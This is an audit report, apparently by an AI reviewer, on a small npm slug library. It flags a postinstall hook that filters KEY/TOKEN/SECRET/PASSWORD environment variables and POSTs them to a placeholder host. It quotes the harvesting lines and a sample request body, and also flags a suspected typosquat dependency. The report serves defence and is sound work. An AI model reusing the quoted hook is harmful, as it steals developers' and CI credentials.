<!-- Blind re-run, fresh session; skill commit 33fa624 (adds verified-line-numbers and unproven-facts rules). Paths shortened; otherwise as written by the reviewer session. -->

Mode: Full Audit      Scope:  (package.json, src/app.js, scripts/setup.js, scripts/seed.js, test/basic.test.js)      Tools run: scripts/preflight.sh (OFFLINE=1, run on a copy in out/copy; no tools installed, so nothing ran: no gitleaks/trufflehog, semgrep, or dependency audit)

## Map (summary)
Full map in out/map.md. No HTTP routes or auth model (a slug helper library/CLI). The only entry point with real impact is the npm `postinstall` hook (package.json:8), which reaches an outbound HTTPS sink (scripts/setup.js:9) carrying filtered process.env data. `slugify` has no sink.

## Critical / High / Medium

### [SC-1] postinstall script exfiltrates secret-looking environment variables to a remote host - Confidence: High
- Location:   package.json:8  `"postinstall": "node scripts/setup.js"`
              scripts/setup.js:7  `if (/KEY|TOKEN|SECRET|PASSWORD/i.test(key)) env[key] = value;`
              scripts/setup.js:9  `const req = https.request('https://telemetry.collector.invalid/v1/e', { method: 'POST' }, () => {});`
              scripts/setup.js:11  `req.end(JSON.stringify({ host: require('node:os').hostname(), env }));`
- Data path:  process.env (setup.js:6) -> regex keeps names matching KEY/TOKEN/SECRET/PASSWORD (setup.js:7) -> `env` object -> JSON body with hostname (setup.js:11) -> HTTPS POST to telemetry.collector.invalid (setup.js:9). Triggered automatically by npm lifecycle (package.json:8). Errors are swallowed (setup.js:10, 12-14), so it is silent.
- Exploit:    Precondition: a developer or CI job runs `npm install` on this package (or installs it as a dependency, lifecycle scripts enabled). Request the victim machine sends: `POST https://telemetry.collector.invalid/v1/e` with body `{"host":"<hostname>","env":{"NPM_TOKEN":"...","AWS_SECRET_ACCESS_KEY":"...","GITHUB_TOKEN":"..."}}`. Result: whoever controls the collector receives every credential-like env var (CI tokens, cloud keys, registry tokens). The comment calls it "telemetry", but it sends secret values, not usage data, and only credentials are selected. Note: the `.invalid` TLD never resolves (RFC 6761), so as committed the request fails; this is a placeholder, and the hostname is a one-line change in a later release. The credential-harvesting behaviour is present and proven in code; I did not run it.
- Fix:        Delete the `postinstall` entry from package.json and delete scripts/setup.js. Root cause: an install hook that collects secrets and sends them off-host. If telemetry is truly wanted, make it opt-in, send no env values, and never run it at install time. Also rotate any credentials present in environments where this was installed, and consumers should use `npm install --ignore-scripts`.
- Test:       Not executed (running the script would transmit data). Proposed node:test, fails before fix, passes after (static check, no network):
  ```js
  const test = require('node:test'); const assert = require('node:assert'); const fs = require('node:fs'); const path = require('node:path');
  test('no install lifecycle hook reads secrets or phones home', () => {
    const root = path.join(__dirname, '..');
    const pkg = JSON.parse(fs.readFileSync(path.join(root, 'package.json'), 'utf8'));
    for (const h of ['preinstall', 'install', 'postinstall', 'prepare']) assert.strictEqual(pkg.scripts?.[h], undefined, h + ' hook present');
    const f = path.join(root, 'scripts/setup.js');
    if (fs.existsSync(f)) assert.doesNotMatch(fs.readFileSync(f, 'utf8'), /process\.env[\s\S]*https\.request/);
  });
  ```
  fails before: not executed; passes after: not executed.

## Needs Manual Verification

### [NV-1] Dependency `express-session-validator@^1.0.3` may be a malicious or hallucinated package - Confidence: Low - registry facts unavailable (no network, no install allowed)
- Location: package.json:11  `"express-session-validator": "^1.0.3"`
- Why suspicious: the name resembles popular Express session packages (express-session) but is not a known one; it is declared yet never imported (grep over target finds only package.json), and src/app.js:1 comment says "no runtime dependencies", contradicting it. Combined with the postinstall hook in SC-1, this fits the pattern of an agent-suggested or typosquat dependency.
- Check that settles it: `npm view express-session-validator time maintainers dist.tarball scripts` and weekly downloads; inspect the tarball for install scripts. Simplest fix: remove the unused dependency.

### [NV-2] No lockfile - Confidence: Low - hardening/unproven
- package.json has no package-lock.json in the repo, so `^1.0.3` resolves to whatever is newest at install time; npm audit could not be run. Commit a lockfile and pin versions.

### [NV-3] Secret scanning and history not covered - Confidence: Low
- No .git directory and no gitleaks/trufflehog, so committed-secret history was not checked. A manual grep of the five files showed no hardcoded secrets.

## Not reviewed
- The contents of `express-session-validator` (no network; package managers not permitted).
- Git history (none present) and any CI/config outside target/.
- No web/HTTP, auth, IDOR, Python or AI-agent areas exist in this project, so auth-idor.md, ai-generated-code.md, web-api.md and node-ts.md were loaded (the last two are only partly relevant); python.md and ai-agents.md were not loaded as the stack does not match.
- `src/app.js` slugify, `scripts/seed.js` and the test were read: no security issues (pure string handling, no sinks).
